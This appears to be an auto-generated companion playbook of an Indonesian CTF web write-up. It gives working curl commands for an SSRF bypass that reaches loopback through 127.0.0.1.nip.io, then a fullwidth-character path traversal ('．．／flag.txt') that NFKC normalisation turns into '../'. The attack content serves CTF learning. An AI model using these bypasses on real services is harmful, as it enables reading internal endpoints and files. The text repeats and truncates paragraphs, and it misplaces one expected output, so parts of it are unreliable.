# InsightFlow ~ dari kotak pencarian sampe dapet flag lewat fullwidth titik

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-07E2C4EFF04D64C6`
> Repository: infiniti-ux/CTF-POLRI-26-WU
> Original path: WEB/Pointer/README.md
> Source: https://github.com/infiniti-ux/CTF-POLRI-26-WU/blob/bfa515b01efc67fa360672f3224e59e9e0b7e952/WEB/Pointer/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** CTF POLRI 26 WU
**Difficulty:** 

## Description

Jadi tantangannya bilang: "tim ops bangga punya next-gen edge WAF, semua scanner memantul. Cuma endpoint GET /api/products?q=... yang terbuka. Temuin baris flag yang menurut ops mustahil dijangkau lewat kotak pencarian." Oke, pertama gw coba akses rootnya: Balikannya JSON biasa: Gw coba cari produk: Dapet Quantum Router X1. Oke, database kecil. Coba q=1, q=% (wildcard LIKE) — balik semua 10 baris. Nggak ada apa-apa yang mencurigakan. Terus gw coba inject SQL. WAF-nya ketat banget: ' (quote) → 403 " (double quote) → 403 , /*, SELECT, UNION, INSERT, UPDATE, DELETE → semua 403 OR 1=1, AND 1=1 → 403 juga Backtick () → 403 Tapi OR 1>0 atau OR TRUE lolos (200). Coba inject dengan OR tanpa angka? C

## Concept

Jadi tantangannya bilang: "tim ops bangga punya next-gen edge WAF, semua scanner memantul. Cuma endpoint GET /api/products?q=... yang terbuka. Temuin baris flag yang menurut ops mustahil dijangkau lewat kotak pencarian." Oke, pertama gw coba akses rootnya: Balikannya JSON biasa: Gw coba cari produk: Dapet Quantum Router X1. Oke, database kecil. Coba q=1, q=% (wildcard LIKE) — balik semua 10 baris. Nggak ada apa-apa yang mencurigakan. Terus gw coba inject SQL. WAF-nya ketat banget: ' (quote) → 403 " (double quote) → 403 , /*, SELECT, UNION, INSERT, UPDATE, DELETE → semua 403 OR 1=1, AND 1=1 → 403 juga Backtick () → 403 Tapi OR 1>0 atau OR TRUE lolos (200). Coba inject dengan OR tanpa angka? C

## Objective

Reproduce the documented solution for InsightFlow ~ dari kotak pencarian sampe dapet flag lewat fullwidth titik and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- awalnya: coba-coba endpoint `8089
- awalnya: coba-coba endpoint `8089` (command 2)
- scan port: eh, ternyata ada banyak layanan
- scan port: eh, ternyata ada banyak layanan (command 2)

## Tools

curl, python, file

## Phases

### analysis: awalnya: coba-coba endpoint `8089`

Jadi tantangannya bilang: "tim ops bangga punya next-gen edge WAF, semua scanner memantul. Cuma endpoint GET /api/products?q=... yang terbuka. Temuin baris flag yang menurut ops mustahil dijangkau lewat kotak pencarian." Oke, pertama gw coba akses rootnya: Balikannya JSON biasa: Gw coba cari produk: Dapet Quantum Router X1. Oke, database kecil. Coba q=1, q=% (wildcard LIKE) — balik semua 10 baris. Nggak ada apa-apa yang mencurigakan. Terus gw coba inject SQL. WAF-nya ketat banget: ' (quote) → 40

```bash
curl -s http://{target_ip}:8089/
```

**Expected:** {"service":"InsightFlow Analytics API","version":"3.2.1","endpoints":["/api/health","/api/products?q="]}

### analysis: awalnya: coba-coba endpoint `8089` (command 2)

Jadi tantangannya bilang: "tim ops bangga punya next-gen edge WAF, semua scanner memantul. Cuma endpoint GET /api/products?q=... yang terbuka. Temuin baris flag yang menurut ops mustahil dijangkau lewat kotak pencarian." Oke, pertama gw coba akses rootnya: Balikannya JSON biasa: Gw coba cari produk: Dapet Quantum Router X1. Oke, database kecil. Coba q=1, q=% (wildcard LIKE) — balik semua 10 baris. Nggak ada apa-apa yang mencurigakan. Terus gw coba inject SQL. WAF-nya ketat banget: ' (quote) → 40

```bash
curl -s "http://{target_ip}:8089/api/products?q=Router"
```

**Expected:** {"service":"InsightFlow Analytics API","version":"3.2.1","endpoints":["/api/health","/api/products?q="]}

### recon: scan port: eh, ternyata ada banyak layanan

Gw coba scan port sekitar 8080-8085: Hasil: Aha! Port 8083 namanya Pointers, ada fitur "preview any URL". Ini mencurigakan. Gw buka halaman depannya, ada form input URL + tombol preview. Gw cek source HTML-nya, ternyata frontend-nya kirim POST ke /api/preview dengan body JSON {"url":"..."}.

```bash
for p in 8080 8081 8082 8083 8084 8085; do
  echo -n ":$p -> "; curl -s -o /dev/null -w "%{http_code}" --connect-timeout 2 "http://{target_ip}:$p/"
  echo
done
```

### recon: scan port: eh, ternyata ada banyak layanan (command 2)

Gw coba scan port sekitar 8080-8085: Hasil: Aha! Port 8083 namanya Pointers, ada fitur "preview any URL". Ini mencurigakan. Gw buka halaman depannya, ada form input URL + tombol preview. Gw cek source HTML-nya, ternyata frontend-nya kirim POST ke /api/preview dengan body JSON {"url":"..."}.

Documented artifact:
:8080 -> 200  (StashBox — login/register)
:8081 -> 200  (CloudNest — internal doc)
:8082 -> 404
:8083 -> 200  (Pointers — link preview!)
:8084 -> 000
:8085 -> 000

### analysis: eksplorasi Pointers (`8083`)

Gw coba preview https://example.com, balik snippet HTML biasa. Oke, ini proxy fetch. Terus gw coba akses /api/links (nggak sengaja nemu lewat coba-coba endpoint): Balikannya array link pendek. Ada beberapa yang mencurigakan: /go/p2u → http://127.0.0.1:9000/flag /go/p2t → http://127.0.0.1:9000/flag /go/p2q → http://127.0.0.1:9000/internal/snapshot?file=．．／flag.txt /go/p2r → http://127.0.0.1:9000/flag (title kv1) Wait, 127.0.0.1:9000? Ini layanan loopback internal. Gw coba akses langsung dari luar

```bash
curl -s http://{target_ip}:8083/api/links | python3 -m json.tool | head -n 40
```

### analysis: eksplorasi Pointers (`8083`) (command 2)

Gw coba preview https://example.com, balik snippet HTML biasa. Oke, ini proxy fetch. Terus gw coba akses /api/links (nggak sengaja nemu lewat coba-coba endpoint): Balikannya array link pendek. Ada beberapa yang mencurigakan: /go/p2u → http://127.0.0.1:9000/flag /go/p2t → http://127.0.0.1:9000/flag /go/p2q → http://127.0.0.1:9000/internal/snapshot?file=．．／flag.txt /go/p2r → http://127.0.0.1:9000/flag (title kv1) Wait, 127.0.0.1:9000? Ini layanan loopback internal. Gw coba akses langsung dari luar

```bash
curl -s "http://{target_ip}:9000/"
```

### exploitation: SSRF bypass: `nip.io`

Gw coba preview URL http://127.0.0.1:9000/: Balik: Oke, ada guard. Gw baca source server.js (nanti gw jelasin cara bacanya) ternyata guardUrl() pakai net.isIPv4() buat blokir IP privat. Kalo hostname bukan literal IPv4, dia skip check. Terus gw ingat trik nip.io — 127.0.0.1.nip.io resolve ke 127.0.0.1 tapi bukan string IP murni (net.isIPv4 = false). Gw coba: BINGO! Balik: Jadi gw dapet akses ke kontrol internal :9000 lewat Pointers. Snippet-nya bilang: Oke, ini jalan masuk.

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1:9000/"}' \
  http://{target_ip}:8083/api/preview
```

**Expected:** {"ok":false,"error":"refused: that target is on a private/internal network"}
...
{"ok":true,"status":200,"finalUrl":"http://127.0.0.1.nip.io:9000/","snippet":"pointers control-plane (internal)\n..."}

### exploitation: SSRF bypass: `nip.io` (command 2)

Gw coba preview URL http://127.0.0.1:9000/: Balik: Oke, ada guard. Gw baca source server.js (nanti gw jelasin cara bacanya) ternyata guardUrl() pakai net.isIPv4() buat blokir IP privat. Kalo hostname bukan literal IPv4, dia skip check. Terus gw ingat trik nip.io — 127.0.0.1.nip.io resolve ke 127.0.0.1 tapi bukan string IP murni (net.isIPv4 = false). Gw coba: BINGO! Balik: Jadi gw dapet akses ke kontrol internal :9000 lewat Pointers. Snippet-nya bilang: Oke, ini jalan masuk.

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1.nip.io:9000/"}' \
  http://{target_ip}:8083/api/preview
```

**Expected:** {"ok":false,"error":"refused: that target is on a private/internal network"}
...
{"ok":true,"status":200,"finalUrl":"http://127.0.0.1.nip.io:9000/","snippet":"pointers control-plane (internal)\n..."}

### exploitation: SSRF bypass: `nip.io` (command 3)

Gw coba preview URL http://127.0.0.1:9000/: Balik: Oke, ada guard. Gw baca source server.js (nanti gw jelasin cara bacanya) ternyata guardUrl() pakai net.isIPv4() buat blokir IP privat. Kalo hostname bukan literal IPv4, dia skip check. Terus gw ingat trik nip.io — 127.0.0.1.nip.io resolve ke 127.0.0.1 tapi bukan string IP murni (net.isIPv4 = false). Gw coba: BINGO! Balik: Jadi gw dapet akses ke kontrol internal :9000 lewat Pointers. Snippet-nya bilang: Oke, ini jalan masuk.

Documented artifact:
pointers control-plane (internal)

routes:
  GET /internal/status
  GET /internal/snapshot?file=    read a cached snapshot from ./snapshots

example: /internal/snapshot?file=welcome.txt

**Expected:** {"ok":false,"error":"refused: that target is on a private/internal network"}
...
{"ok":true,"status":200,"finalUrl":"http://127.0.0.1.nip.io:9000/","snippet":"pointers control-plane (internal)\n..."}

### analysis: internal snapshot endpoint (`:9000`)

Gw coba baca welcome.txt: Balik snippet yang panjang — isinya penjelasan tentang direktori snapshots dan catatan: "Files are read relative to this snapshots/ directory. Nothing sensitive lives in here — the app's config and secrets sit one level up in the application root. Note: filenames are path-checked (no slashes / parent refs) and then normalized (NFKC) so international filenames resolve to the same cache entry." Aha! Ini clue penting. Path dicek dulu (blok . dan / biasa?), terus dinormalis

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1.nip.io:9000/internal/snapshot?file=welcome.txt"}' \
  http://{target_ip}:8083/api/preview
```

### exploitation: fullwidth dots (`．` / `／`) — NFKC bypass

Gw baca source server.js (gw dapet lewat baca file internal, nanti dijelasin), ternyata filter path pakai regex yang blok karakter . dan / biasa, tapi nggak blok fullwidth (U+FF0E = ．, U+FF0F = ／). Terus filenameNormalization = NFKC. Di NFKC, fullwidth dot dan slash diubah ke ASCII biasa (. dan /). Jadi payload: Sebelum NFKC: ．．／flag.txt → lolos filter (bukan ., bukan /) Sesudah NFKC: ../flag.txt → traversal ke parent direktori (snapshots → /app) Gw coba: Output: Dapet!

```bash
file=．．／flag.txt
```

### exploitation: fullwidth dots (`．` / `／`) — NFKC bypass (command 2)

Gw baca source server.js (gw dapet lewat baca file internal, nanti dijelasin), ternyata filter path pakai regex yang blok karakter . dan / biasa, tapi nggak blok fullwidth (U+FF0E = ．, U+FF0F = ／). Terus filenameNormalization = NFKC. Di NFKC, fullwidth dot dan slash diubah ke ASCII biasa (. dan /). Jadi payload: Sebelum NFKC: ．．／flag.txt → lolos filter (bukan ., bukan /) Sesudah NFKC: ../flag.txt → traversal ke parent direktori (snapshots → /app) Gw coba: Output: Dapet!

```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1.nip.io:9000/internal/snapshot?file=\uff0e\uff0e\uff0fflag.txt"}' \
  http://{target_ip}:8083/api/preview
```

## Source

- Repository: `infiniti-ux/CTF-POLRI-26-WU`
- Path: `WEB/Pointer/README.md`
- Commit: `bfa515b01efc67fa360672f3224e59e9e0b7e952`
- URL: https://github.com/infiniti-ux/CTF-POLRI-26-WU/blob/bfa515b01efc67fa360672f3224e59e9e0b7e952/WEB/Pointer/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
